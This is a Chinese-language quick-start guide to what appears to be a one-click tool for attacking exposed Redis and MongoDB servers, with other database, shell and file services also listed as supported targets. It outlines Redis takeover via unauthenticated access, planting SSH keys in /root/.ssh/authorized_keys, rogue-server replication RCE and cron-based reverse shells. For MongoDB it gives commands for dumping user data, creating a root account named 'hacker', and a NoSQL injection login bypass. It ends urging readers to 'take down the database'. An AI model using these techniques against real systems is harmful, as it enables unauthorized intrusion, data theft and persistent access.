# Redis和MongoDB快速攻击指南

## 🎯 现在支持的NoSQL数据库

- **Redis (6379)** ✅
- **MongoDB (27017)** ✅

---

## 🚀 快速使用

### Redis攻击

```
1. 扫描 → 发现端口6379
2. 点击"🔥 一键攻击"
3. 系统自动尝试：
   • 无密码连接
   • 常见弱密码
4. 攻击成功 → 显示Redis信息
5. 根据建议进行下一步攻击
```

### MongoDB攻击

```
1. 扫描 → 发现端口27017
2. 点击"🔥 一键攻击"
3. 系统自动尝试：
   • 无认证连接
   • 常见弱密码
4. 攻击成功 → 显示数据库列表
5. 根据建议进行下一步攻击
```

---

## 💡 Redis攻击方法

### 1. 未授权访问（最常见）
- Redis没有设置密码
- 可以直接连接
- 可以读写所有数据

### 2. 写入SSH公钥
```bash
# 获取shell的最佳方法
1. 生成SSH密钥对
2. 将公钥写入 /root/.ssh/authorized_keys
3. SSH登录获取shell
```

### 3. 主从复制RCE
```bash
# 利用Redis主从复制加载恶意模块
工具: redis-rogue-server
```

### 4. 写入Crontab
```bash
# 写入定时任务反弹shell
1. 写入 /var/spool/cron/root
2. 等待cron执行
3. 获取反弹shell
```

---

## 💡 MongoDB攻击方法

### 1. 未授权访问（最常见）
- MongoDB没有启用认证
- 可以直接连接
- 可以读写所有数据库

### 2. 数据窃取
```javascript
// 枚举所有数据库
show dbs

// 查看集合
use myapp
show collections

// 查询数据
db.users.find()
```

### 3. 创建管理员
```javascript
// 创建root用户
use admin
db.createUser({
  user: "hacker",
  pwd: "password",
  roles: ["root"]
})
```

### 4. NoSQL注入
```javascript
// 绕过认证
{username: "admin", password: {$ne: ""}}
```

---

## 📊 攻击成功后会显示

### Redis
- ✅ Redis版本
- ✅ 操作系统
- ✅ 架构（32/64位）
- ✅ Keys数量
- ✅ 潜在攻击向量
- ✅ 下一步建议

### MongoDB
- ✅ MongoDB版本
- ✅ 数据库列表
- ✅ 数据库数量
- ✅ 潜在攻击向量
- ✅ 下一步建议

---

## 🎯 完整支持列表

### NoSQL数据库 ⭐ 新增
- Redis (6379) ✅
- MongoDB (27017) ✅

### 关系型数据库
- MySQL (3306) ✅
- PostgreSQL (5432) ✅
- MSSQL (1433) ✅

### Shell类
- Telnet (23) ✅
- SSH (22) ✅
- WinRM (5985) ✅

### 文件浏览器类
- FTP (21) ✅
- SMB (445) ✅

### 信息收集类
- MSRPC (135) ✅
- NetBIOS (139) ✅

---

## ✅ 现在就试试！

扫描目标 → 找到6379或27017 → 点击攻击 → 拿下数据库！
